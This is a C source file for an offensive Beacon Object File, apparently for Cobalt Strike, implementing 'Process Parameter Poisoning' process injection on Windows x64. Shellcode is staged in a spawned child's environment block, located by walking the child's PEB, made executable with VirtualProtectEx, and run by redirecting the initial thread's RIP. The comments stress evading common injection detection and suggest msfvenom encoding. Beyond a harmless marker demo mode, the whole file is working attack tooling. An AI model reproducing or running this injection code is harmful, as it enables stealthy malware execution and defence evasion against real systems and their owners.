/* p3inject.c — Process Parameter Poisoning (P³) execution BOF.
 *
 * Best-practice tradecraft adopted from Orange-Cyberdefense/p3-loader:
 *
 *   1. CreateProcessW spawns a sacrificial child and passes the payload in the
 *      child's ENVIRONMENT block (lpEnvironment). The KERNEL copies that block
 *      verbatim into the child's address space during process creation — so the
 *      cross-process write is done by Windows, not by VirtualAllocEx +
 *      WriteProcessMemory (the classic injection tells never fire).
 *   2. NtQueryInformationProcess + ReadProcessMemory walk the child PEB
 *      (PEB->ProcessParameters->Environment) to LOCATE the staged bytes — three
 *      read-only operations, no writes.
 *   3. VirtualProtectEx flips that region executable and Get/SetThreadContext
 *      re-points the child's INITIAL thread RIP at it — no CreateRemoteThread,
 *      no QueueUserAPC, and (per p3-loader) no CREATE_SUSPENDED / SuspendThread.
 *
 * Two modes:
 *   - default (no shellcode): stage a marker, walk the child PEB, read the bytes
 *     back and confirm the staging+location mechanism, then terminate the child.
 *     A safe, self-verifying demo with no execution redirect.
 *   - shellcode arg (--): stage the payload, locate it, VirtualProtectEx → RX,
 *     and hijack the initial thread's RIP. The full technique.
 *
 * Windows-x64 only. AUTHORIZED RED-TEAM USE ONLY. Detection + rest-gaps: README.md.
 */
#include "bofdefs.h"

#ifdef _WIN32

/* Sentinel in .data (non-zero) — keeps the object out of a pure-.bss shape and
 * documents the env variable name the child is probed for. */
static volatile u32 g_marker_len = 3;

static void zero(u8 *dst, int n)               { for (int i = 0; i < n; i++) dst[i] = 0; }
static void byte_copy(u8 *dst, const u8 *s, int n) { for (int i = 0; i < n; i++) dst[i] = s[i]; }
static int  ascii_len(const char *s)           { int n = 0; while (s[n]) n++; return n; }

/* Widen an ASCII path into a caller-provided WCHAR buffer (null-terminated). */
static void ascii_to_wide(WCHAR *dst, const char *src) {
    int i = 0;
    for (; src[i]; i++) dst[i] = (WCHAR)(u8)src[i];
    dst[i] = 0;
}

/* Find the 3-byte marker "P3=" in a buffer; returns its index or -1. */
static int find_marker(const u8 *hay, int haylen) {
    for (int i = 0; i + 3 <= haylen; i++) {
        if (hay[i] == 'P' && hay[i + 1] == '3' && hay[i + 2] == '=') return i;
    }
    return -1;
}

void go(char *args, int len) {
    int   scLen = 0, tgtLen = 0;
    char *sc = 0, *tgt = 0;
    if (args && len > 0) {
        datap parser;
        BeaconDataParse(&parser, args, len);
        sc  = BeaconDataExtract(&parser, &scLen);   /* payload bytes (optional) */
        tgt = BeaconDataExtract(&parser, &tgtLen);  /* target EXE path (optional) */
    }
    int shellcodeMode = (sc && scLen > 0);

    /* Marker-mode payload when no shellcode was supplied. */
    static const u8 demoMarker[] = "P3_STAGE_VERIFY_OK";
    const u8 *payload = shellcodeMode ? (const u8 *)sc : demoMarker;
    int payLen        = shellcodeMode ? scLen : (int)sizeof(demoMarker) - 1;

    /* Reject NUL bytes: the environment value is a C string, a NUL truncates it.
     * (Upstream p3-loader's ShellCodeWriter XOR-encodes to dodge this — see the
     * README rest-gap; here we require a NUL-free payload, e.g. msfvenom -b '\x00'.) */
    if (shellcodeMode) {
        for (int i = 0; i < payLen; i++) {
            if (payload[i] == 0) {
                BeaconPrintf(CALLBACK_ERROR,
                    "payload contains a NUL byte at offset %d — the env-block vector needs a NUL-free payload (encode it, e.g. msfvenom -b '\\x00')", i);
                return;
            }
        }
    }

    /* Build the ANSI environment block: "P3=" + payload + double-NUL. */
    int envLen = 3 + payLen + 2;
    u8 *envBlk = (u8 *)KERNEL32$VirtualAlloc(0, (u64)envLen, MEM_COMMIT_RESERVE, PAGE_READWRITE);
    if (!envBlk) { BeaconPrintf(CALLBACK_ERROR, "VirtualAlloc(env) failed (err=%lu)", KERNEL32$GetLastError()); return; }
    envBlk[0] = 'P'; envBlk[1] = '3'; envBlk[2] = '=';
    byte_copy(envBlk + 3, payload, payLen);
    envBlk[3 + payLen] = 0;
    envBlk[3 + payLen + 1] = 0;

    /* Widen the target path (default: notepad). */
    static const char *defApp = "C:\\Windows\\System32\\notepad.exe";
    const char *appA = (tgt && tgtLen > 0) ? tgt : defApp;
    /* tgt from BeaconDataExtract is NUL-terminated by the packer; guard length. */
    int appN = ascii_len(appA);
    if (appN > 500) { BeaconPrintf(CALLBACK_ERROR, "target path too long"); return; }
    WCHAR appW[512];
    ascii_to_wide(appW, appA);

    /* CreateProcessW: NOT suspended, ANSI env (no CREATE_UNICODE_ENVIRONMENT). */
    __attribute__((aligned(16))) u8 si[104];
    zero(si, sizeof(si));
    *(DWORD *)si = sizeof(si);              /* STARTUPINFOW.cb */
    PROCESS_INFORMATION pi; zero((u8 *)&pi, (int)sizeof(pi));

    if (!KERNEL32$CreateProcessW(appW, 0, 0, 0, 0 /*no inherit*/, CREATE_NO_WINDOW,
                                 envBlk, 0, si, &pi)) {
        BeaconPrintf(CALLBACK_ERROR, "CreateProcessW(%s) failed (err=%lu)", appA, KERNEL32$GetLastError());
        return;
    }

    /* Locate the child PEB → ProcessParameters → Environment. */
    __attribute__((aligned(16))) u8 pbi[48];
    zero(pbi, sizeof(pbi));
    u32 retLen = 0;
    if (NTDLL$NtQueryInformationProcess(pi.hProcess, ProcessBasicInformation, pbi, sizeof(pbi), &retLen) != 0) {
        BeaconPrintf(CALLBACK_ERROR, "NtQueryInformationProcess failed"); goto kill;
    }
    u64 pebAddr = *(u64 *)(pbi + 8);
    u64 rd = 0, ppParams = 0, envRemote = 0;
    if (!KERNEL32$ReadProcessMemory(pi.hProcess, (PVOID)(pebAddr + PEB_OFF_PROCESSPARAMS), &ppParams, 8, &rd) || rd != 8) {
        BeaconPrintf(CALLBACK_ERROR, "read PEB->ProcessParameters failed (err=%lu)", KERNEL32$GetLastError()); goto kill;
    }
    if (!KERNEL32$ReadProcessMemory(pi.hProcess, (PVOID)(ppParams + RUPP_OFF_ENVIRONMENT), &envRemote, 8, &rd) || rd != 8) {
        BeaconPrintf(CALLBACK_ERROR, "read ProcessParameters->Environment failed (err=%lu)", KERNEL32$GetLastError()); goto kill;
    }

    /* Read the child env block back and find our verbatim "P3=" entry. */
    u8 buf[1024];
    int scan = envLen < (int)sizeof(buf) ? envLen : (int)sizeof(buf);
    zero(buf, sizeof(buf));
    if (!KERNEL32$ReadProcessMemory(pi.hProcess, (PVOID)envRemote, buf, (u64)scan, &rd) || rd == 0) {
        BeaconPrintf(CALLBACK_ERROR, "read child environment failed (err=%lu)", KERNEL32$GetLastError()); goto kill;
    }
    int mi = find_marker(buf, (int)rd);
    if (mi < 0) { BeaconPrintf(CALLBACK_ERROR, "staged marker not found in child environment"); goto kill; }
    u64 payloadAddr = envRemote + (u64)mi + 3;

    if (!shellcodeMode) {
        /* Demo: prove the bytes landed, then clean up (leave-no-trace). */
        BeaconPrintf(CALLBACK_OUTPUT,
            "P3 staging verified: pid=%lu, child env @ 0x%llx, payload (%d bytes) staged @ 0x%llx via CreateProcessW env block (kernel-written; no VirtualAllocEx/WriteProcessMemory). Demo marker read back OK — terminating child.",
            (unsigned long)pi.dwProcessId, (unsigned long long)envRemote, payLen, (unsigned long long)payloadAddr);
        goto kill;
    }

    /* Shellcode: flip the staged region executable, hijack the initial thread RIP. */
    DWORD oldProt = 0;
    if (!KERNEL32$VirtualProtectEx(pi.hProcess, (PVOID)payloadAddr, (u64)payLen, PAGE_EXECUTE_READWRITE, &oldProt)) {
        BeaconPrintf(CALLBACK_ERROR, "VirtualProtectEx(RX) failed (err=%lu)", KERNEL32$GetLastError()); goto kill;
    }
    __attribute__((aligned(16))) u8 ctx[CTX_SIZE];
    zero(ctx, sizeof(ctx));
    *(u32 *)(ctx + CTX_OFF_FLAGS) = CONTEXT_CONTROL_X64;
    if (!KERNEL32$GetThreadContext(pi.hThread, ctx)) {
        BeaconPrintf(CALLBACK_ERROR, "GetThreadContext failed (err=%lu)", KERNEL32$GetLastError()); goto kill;
    }
    *(u64 *)(ctx + CTX_OFF_RIP) = payloadAddr;
    if (!KERNEL32$SetThreadContext(pi.hThread, ctx)) {
        BeaconPrintf(CALLBACK_ERROR, "SetThreadContext failed (err=%lu)", KERNEL32$GetLastError()); goto kill;
    }
    /* Not suspended → the initial thread runs into the redirected RIP on its own. */
    KERNEL32$CloseHandle(pi.hThread);
    KERNEL32$CloseHandle(pi.hProcess);
    BeaconPrintf(CALLBACK_OUTPUT,
        "P3 injection: pid=%lu, %d bytes staged in the env block @ 0x%llx, marked RX, initial-thread RIP redirected (no VirtualAllocEx/WriteProcessMemory/CreateRemoteThread/suspend).",
        (unsigned long)pi.dwProcessId, payLen, (unsigned long long)payloadAddr);
    return;

kill:
    KERNEL32$TerminateProcess(pi.hProcess, 0);
    KERNEL32$CloseHandle(pi.hThread);
    KERNEL32$CloseHandle(pi.hProcess);
}

#else
void go(char *args, int len) { (void)args; (void)len; }
#endif
